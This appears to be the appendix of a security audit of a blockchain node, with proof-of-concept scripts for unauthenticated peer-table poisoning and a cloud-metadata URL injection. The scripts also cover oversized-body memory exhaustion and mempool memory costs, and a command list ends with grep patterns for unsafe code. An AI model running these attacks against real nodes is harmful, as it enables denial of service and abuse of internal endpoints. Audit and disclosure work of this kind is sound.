### A.1 `repro_gossip_http.py` — anonymous peer-table poisoning over HTTP

```python
"""Repro: an anonymous HTTP client fills the peer table via POST /v1/gossip."""

from hashlib import sha256

from fastapi.testclient import TestClient

from sccp.chain.chain import Chain
from sccp.chain.mempool import Mempool
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.node.app import create_app
from sccp.node.service import NodeService, default_genesis_path

chain = Chain.from_genesis_file(DEVNET, str(default_genesis_path("devnet")), params=DEVNET)
service = NodeService(
    params=DEVNET,
    chain=chain,
    mempool=Mempool(params=DEVNET, tip_state=chain.state),
)
client = TestClient(create_app(service))

stranger = hybrid_keypair_from_seed(sha256(b"audit/stranger").digest())
sender = encode_address(stranger.public_key_bytes, DEVNET)

def post(url: str) -> tuple[int, str]:
    response = client.post(
        "/v1/gossip",
        json={
            "network": DEVNET.network_id,
            "kind": "peer",
            "payload": {"url": url},
            "sender": sender,
            "signature": "00" * 64,
        },
    )
    return response.status_code, response.text[:120]

print("known key for sender:", service.known_public_key(sender))
print("first post:", post("http://169.254.169.254/latest/meta-data/"))

accepted = 0
last = ""
for index in range(200):
    status, last = post(f"http://junk{index}.example/")
    if status != 200:
        break
    accepted += 1

print(f"accepted junk URLs: {accepted}, next status: {status} body: {last}")
peers = client.get("/v1/peers").json()
print("reported peers:", len(peers))
print("sample:", [peer["url"] for peer in peers[:3]])
```

Output: quoted in F-01.

### A.2 `repro_gossip.py` — the same effect plus the fanout consequence

```python
"""Repro: unauthenticated PEER gossip poisons the peer table (devnet)."""

from hashlib import sha256

from sccp.chain.chain import Chain
from sccp.chain.mempool import Mempool
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.node.p2p import MAX_FANOUT, GossipEnvelope
from sccp.node.service import NodeService, default_genesis_path

chain = Chain.from_genesis_file(DEVNET, str(default_genesis_path("devnet")), params=DEVNET)
service = NodeService(
    params=DEVNET,
    chain=chain,
    mempool=Mempool(params=DEVNET, tip_state=chain.state),
)

# A key nobody registered: the node does not know its public key, so it takes
# the address on trust and never checks the envelope signature.
stranger = hybrid_keypair_from_seed(sha256(b"audit/stranger").digest())
spoofed_sender = encode_address(stranger.public_key_bytes, DEVNET)
print("sender:", spoofed_sender, "| known key:", service.known_public_key(spoofed_sender))

envelope = GossipEnvelope(
    network=DEVNET.network_id,
    kind="peer",
    payload={"url": "http://169.254.169.254/latest/meta-data/"},
    sender=spoofed_sender,
    signature="00" * 64,  # never verified: sender has no registered key
)
result = service.handle_gossip(envelope)
print("accepted:", result.object_id, "| table:", [(r.url, r.address) for r in service.peers.records.values()])

# Fill the 64-slot table with junk to show honest peers can no longer be added.
for index in range(200):
    junk = GossipEnvelope(
        network=DEVNET.network_id,
        kind="peer",
        payload={"url": f"http://junk{index}.example/"},
        sender=spoofed_sender,
        signature="00" * 64,
    )
    try:
        service.handle_gossip(junk)
    except Exception as exc:  # noqa: BLE001 - reporting the failure mode
        print(f"stopped at junk {index}: {type(exc).__name__}: {exc}")
        break
print("table size:", len(service.peers), "| fanout targets:", service.handle_gossip(envelope).fanout, f"(cap {MAX_FANOUT})")
```

The last `handle_gossip(envelope)` repeats a URL that is already in the table, so
`duplicate` is `True` and `apply_gossip` is skipped — but the `fanout` plan is
built from `peers.eligible()` regardless, which is the point: a full table of junk
decides where a relaying client is told to send next. The four targets differ
between runs because `choose_fanout` samples.

### A.3 `repro_bodylimit.py` — one POST, ~200 MB of RSS

```python
"""Repro: a single unauthenticated POST allocates an unbounded body."""

import json
import resource
import time
from hashlib import sha256

from fastapi.testclient import TestClient

from sccp.chain.chain import Chain
from sccp.chain.mempool import Mempool
from sccp.config import DEVNET
from sccp.crypto.address import encode_address
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.node.app import create_app
from sccp.node.service import NodeService, default_genesis_path

chain = Chain.from_genesis_file(DEVNET, str(default_genesis_path("devnet")), params=DEVNET)
service = NodeService(
    params=DEVNET,
    chain=chain,
    mempool=Mempool(params=DEVNET, tip_state=chain.state),
)
app = create_app(service)
client = TestClient(app)

sender = encode_address(hybrid_keypair_from_seed(sha256(b"audit/stranger").digest()).public_key_bytes, DEVNET)

for megabytes in (1, 8, 32):
    body = {
        "network": DEVNET.network_id,
        "kind": "peer",
        "payload": {"url": "http://peer.example/", "junk": "a" * (megabytes * 1024 * 1024)},
        "sender": sender,
        "signature": "00" * 64,
    }
    raw = json.dumps(body).encode()
    started = time.monotonic()
    response = client.post(
        "/v1/gossip",
        content=raw,
        headers={"content-type": "application/json"},
    )
    peak = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss / (1024 * 1024)
    print(
        f"body={len(raw)/1e6:.1f}MB status={response.status_code} "
        f"elapsed={time.monotonic()-started:.2f}s peak_rss={peak:.0f}MB "
        f"mempool={len(service.mempool)} peers={len(service.peers)}"
    )
```

Output: quoted in F-02. Two details worth noting for anyone re-running it:

- `peers=1` is F-01 in miniature — the oversized envelope was *applied*, because
  its `peer` branch runs even though the signature is junk and the payload carries
  32 MB of unused data.
- `ru_maxrss` is bytes on macOS and kibibytes on Linux, so the `/ (1024 * 1024)`
  divisor is only correct on Darwin; on Linux use `/(1024)` to print mebibytes.

### A.4 `repro_mempool_cost.py` — about 13 KB of RSS per pending transfer

```python
"""Measure the RSS an attacker buys per pending transfer."""

import resource

from sccp.chain.chain import Chain
from sccp.chain.genesis import faucet_keypair
from sccp.chain.mempool import Mempool
from sccp.chain.tx import sign_transaction, tx_size
from sccp.config import DEVNET
from sccp.crypto.pq import hybrid_keypair_from_seed
from sccp.node.service import default_genesis_path
from sccp.protocol.models import Transaction, TxType
from sccp.wallet.service import WalletService

chain = Chain.from_genesis_file(DEVNET, str(default_genesis_path("devnet")), params=DEVNET)
faucet = faucet_keypair("devnet")
bob = hybrid_keypair_from_seed(bytes([7]) * 32)
wallet = WalletService(DEVNET, chain.state)
sender = wallet.address_for(faucet)
to = wallet.address_for(bob)
pool = Mempool(params=DEVNET, tip_state=chain.state)


def rss_mb() -> float:
    return resource.getrusage(resource.RUSAGE_SELF).ru_maxrss / (1024 * 1024)


base = rss_mb()
count = 400
for nonce in range(count):
    tx = Transaction(
        network=DEVNET.network_id,
        type=TxType.TRANSFER,
        sender=sender,
        nonce=nonce,
        fee=DEVNET.min_fee,
        payload={"to": to, "amount": 1, "public_key": faucet.public_key_hex},
    )
    pool.add_transaction(sign_transaction(faucet, tx))
after = rss_mb()

print("entries:", len(pool.transactions))
print(f"rss before: {base:.1f} MB  after: {after:.1f} MB  delta: {after - base:.1f} MB")
print(f"delta per entry: {(after - base) * 1024 / count:.1f} KB")
print("serialized bytes per tx:", tx_size(next(iter(pool.transactions.values())).tx))
print("min_fee units:", DEVNET.min_fee)
```

Output (devnet genesis, 400 sequentially nonced transfers at `min_fee`; a second
run printed 4.9 MB and 12.6 KB, so read the per-entry figure as about 13 KB):

```text
entries: 400
rss before: 58.2 MB  after: 63.2 MB  delta: 5.0 MB
delta per entry: 12.9 KB
serialized bytes per tx: 10979
min_fee units: 1000
```

The transfers fund nothing new — the recipient is a second address of the same
attacker — so the ~400,000 units of balance that 400 entries tie up are still the
attacker's; only mined entries ever pay the fee. Dividing 1 ZQWX (100,000,000
units) by the 1000-unit fee gives 100,000 entries, and 100,000 x 13 KB is about
1.3 GB of node RSS per coin of working capital. Like A.3, `ru_maxrss` is bytes on
Darwin and kibibytes on Linux.

## Appendix B — commands run

```sh
.venv/bin/python -m pytest tests/unit/test_gossip.py -q                       # 19 passed
.venv/bin/python -m pytest tests/unit/test_api.py tests/unit/test_faucet.py -q # 42 passed
.venv/bin/python /tmp/repro_gossip_http.py
.venv/bin/python /tmp/repro_gossip.py
.venv/bin/python /tmp/repro_bodylimit.py
.venv/bin/python /tmp/repro_mempool_cost.py
grep -rn "eval(\|exec(\|pickle\|shell=True" src/sccp --include='*.py'
grep -rn "verify=False\|check_hostname" src/sccp --include='*.py'
grep -rn "random\." src/sccp/chain src/sccp/protocol --include='*.py'
grep -rn "time.time()" src/sccp/chain src/sccp/protocol --include='*.py'
grep -rn "peers.remove\|PeerTable(" src/sccp tests --include='*.py'
grep -n "client = \|/v1/gossip\|/v1/peers" src/sccp/node/app.py
grep -n "0o600\|O_EXCL" src/sccp/crypto/wallet.py
```
